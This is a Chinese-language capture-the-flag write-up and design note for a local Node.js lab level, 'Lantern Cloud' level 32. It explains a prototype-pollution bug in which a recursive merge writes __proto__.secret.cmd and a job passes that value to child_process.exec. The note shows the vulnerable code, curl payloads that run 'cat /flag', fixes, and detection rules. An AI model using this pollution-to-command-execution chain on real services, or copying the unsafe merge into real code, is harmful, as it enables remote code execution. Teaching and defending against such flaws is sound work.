# WriteUp · 第 32 关 Lantern Cloud 元数据同步

> 本文件是设计说明与解题记录，不进题面。玩家可见页面受 `docs/conventions.md` 第 2 条约束。

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Lantern Cloud（对象存储与后端服务控制台） |
| 关卡 | 32 元数据同步 |
| 栈 | Node.js 22 / 原生 `http`、`child_process` |
| 镜像 | `upload-labs-next/lantern-32:1` |
| 端口 | 容器 8080，宿主 127.0.0.1:8132 |
| flag | 容器内 `/flag`，`LAB_FLAG` 写入，权限 444 |
| 目录 | `systems/lantern-cloud/levels/32-metadata-sync/` |
| 界面证据 | `docs/evidence/parse-dashboard.md`（Parse Dashboard 源码布局与色值） |

## 2. 环境与启动

```bash
cd systems/lantern-cloud/levels/32-metadata-sync
LAB_FLAG="flag{local_$(openssl rand -hex 16)}" docker compose -f docker/docker-compose.yaml up -d --build
curl -fsS http://127.0.0.1:8132/healthz   # ok
```

基座 `node:22-alpine`；共用 `systems/lantern-cloud/shell/`。容器只监听 127.0.0.1，限制 256 MB / 0.5 CPU，`no-new-privileges`。

## 3. 业务链路

1. `/`：应用概览，显示 Class 数、同步作业数、最近作业。
2. `/sync`：元数据同步。左侧 JSON 映射编辑框与「提交并运行同步」；右侧显示最近作业命令与输出；下方是已同步 Class 表。
3. `POST /api/sync`：接收 JSON 映射，递归合并进应用配置。
4. `POST /api/sync/run`：运行同步作业。作业读取应用配置中的检查命令并执行，输出写入作业记录。
5. `/browser`、`/files`、`/users`、`/logs`：控制台其它模块。

正常流程：提交 `{"classes":{"Product":{"fields":["sku","title","price"]}}}`，作业输出 `sync-ok`，页面显示 Product。

## 4. 相关源码

### 4.1 深层合并（`src/server.js`）

```js
function merge(target, src) {
  for (const key of Object.keys(src)) {
    const value = src[key];
    if (value && typeof value === 'object' && !Array.isArray(value)) {
      if (!target[key] || typeof target[key] !== 'object') target[key] = {};
      merge(target[key], value);
    } else {
      target[key] = value;
    }
  }
}
```

`Object.keys` 只遍历自有键，因此 `JSON.parse` 产生的自有 `__proto__` 会被当成普通键处理。`target['__proto__']` 返回 `Object.prototype`，合并继续写入原型对象。

### 4.2 作业命令（`runJob`）

```js
const secret = state.config.secret;
const cmd = secret && typeof secret.cmd === 'string' && secret.cmd ? secret.cmd : 'echo sync-ok';
exec(cmd, { timeout: 2000, maxBuffer: 1024 * 1024 }, ...)
```

应用配置没有自有 `secret`，所以该字段沿原型链解析。原型被污染后，`state.config.secret` 就是攻击者写入的对象，`cmd` 被 `child_process.exec` 执行。

## 5. 根因

一句话：**递归深层合并把 `__proto__` 当作普通对象键，写入 `Object.prototype`；同步作业又从配置的原型链读取 `secret.cmd` 并交给 `child_process.exec`。**

两个条件缺一不可：

1. 合并函数没有拒绝 `__proto__` / `constructor` / `prototype`，且用属性访问 `target[key]` 而不是 `Object.create(null)` 的安全容器。
2. 业务作业执行配置里的命令，而不是只做数据校验。

## 6. 复现步骤

### 6.1 正常同步

```bash
curl -sS -H 'Content-Type: application/json' \
  -d '{"classes":{"Product":{"fields":["sku","title","price"]}}}' \
  http://127.0.0.1:8132/api/sync
# {"ok":true,"classes":["Product"]}

curl -sS -X POST http://127.0.0.1:8132/api/sync/run
# {"ok":true,"job":{"cmd":"echo sync-ok","output":"sync-ok",...}}
```

### 6.2 负对照

```bash
curl -sS -o /dev/null -w '%{http_code}\n' \
  -H 'Content-Type: application/json' -d '{bad json' http://127.0.0.1:8132/api/sync
# 400
```

未污染时作业只输出 `sync-ok`，不返回目标内容。

### 6.3 预期链

```bash
curl -sS -H 'Content-Type: application/json' \
  -d '{"__proto__":{"secret":{"cmd":"cat /flag"}}}' \
  http://127.0.0.1:8132/api/sync
# {"ok":true,"classes":[...]}

curl -sS -X POST http://127.0.0.1:8132/api/sync/run
# {"ok":true,"job":{"cmd":"cat /flag","output":"flag{...}"}}

curl -sS http://127.0.0.1:8132/sync
# 作业输出：flag{...}
```

要点：`__proto__` 是 JSON 的自有键，`merge` 递归到 `Object.prototype` 后写入 `secret`；作业读取 `state.config.secret.cmd` 时命中原型链。

### 6.4 失败分支

- 提交非法 JSON：400，不合并。
- 只提交 `classes`：作业仍执行默认 `echo sync-ok`，不含 flag。
- 不使用 `__proto__` 而用普通 `secret` 字段：会写入自有 `secret`，但页面/作业只按业务字段读取；测试用普通嵌套对象验证不会误触发。
- 重启容器：内存状态清空，原型污染消失。

## 7. flag 获取与验证

`checks/solve.sh` 实测输出：

```
[4] 预期链：深层合并 __proto__ → 作业命令执行
  ok   包含 __proto__ 的元数据被深层合并
  ok   同步作业执行污染后的命令并返回目标内容
  ok   同步页显示作业输出中的目标内容
  ok   同步页保留作业命令记录
```

作业输出为 `<注入的 flag>`（测试默认值）。

### 验证与结果

`checks/solve.sh` 覆盖 21 项断言：

| 段 | 覆盖 |
|---|---|
| [1] 正常业务 | JSON 提交、Class 同步、作业运行、默认输出、页面展示 |
| [2] 反例 | 非法 JSON 400、普通嵌套合并、未污染不执行目标命令 |
| [3] 无剧透 | 4 个页面/资源关键词扫描 |
| [4] 预期链 | `__proto__` 合并、作业执行 `cat /flag`、返回与页面显示 flag、命令记录 |
| [5] 重置 | down -v 后无残留、正常同步与默认作业仍成立 |

复跑：

```bash
LAB_PORT=18132 bash systems/lantern-cloud/levels/32-metadata-sync/checks/solve.sh
```

## 8. 修复建议

1. **拒绝危险键**：合并前过滤 `__proto__`、`constructor`、`prototype`；或使用 `Object.create(null)` 作为合并容器，避免属性访问触达原型。
2. **安全合并库**：使用经过审计的 deep-merge（如 `lodash.merge` 的新版本）并保持依赖更新；不要自写递归合并处理不可信 JSON。
3. **不执行配置命令**：同步作业的检查命令应由服务端白名单决定，不能从用户可写的配置读取；若必须可配置，使用固定的命令 ID 映射，禁止拼接 shell。
4. **作业沙箱**：若作业需要执行外部程序，使用最小权限用户、无网络、只读文件系统与超时限制；flag 不应放在作业可读的位置。
5. **输入校验**：限制 JSON 深度、键名、总大小；对 `__proto__` 这类键直接返回 400 并记录审计。

## 9. 与真实来源的差异声明

- 机制来源：UTCTF 2024 `Easy Mergers`（对象深层合并污染 `__proto__`，污染 `secret.cmd` 后由 `child_process` 执行）。原始题不含文件上传；本关按 PLAN 的「场景改编」要求，把它放进 Lantern Cloud 的元数据同步业务，上传入口替换为 JSON 配置提交。
- 本关是**自建 Node 应用**，不是 UTCTF 原题源码复现，也不声称复现某个 CVE。
- 界面按 Parse Dashboard 源码的布局与色值自建（`docs/evidence/parse-dashboard.md`），不使用 Parse 商标或素材。
- 报告中「2024 年 UTCTF」的年代与题解细节来自二手题解；本关只保留机制，不把年代/赛事细节写进题面。

## 10. 检测与防御视角

- 审计 JSON 请求中出现 `__proto__`、`constructor`、`prototype` 等键，尤其是嵌套对象。
- 监控配置对象原型被修改：Node 进程内可用 `Object.prototype.hasOwnProperty` 基线比对；生产环境可在请求边界做深拷贝/冻结。
- 作业执行记录中出现 `cat /flag`、`/bin/sh`、管道、重定向等命令特征时告警；限制作业子进程的文件系统与网络访问。
- 对配置读取使用 `Object.hasOwn(config, 'secret')`，不要沿原型链取值。
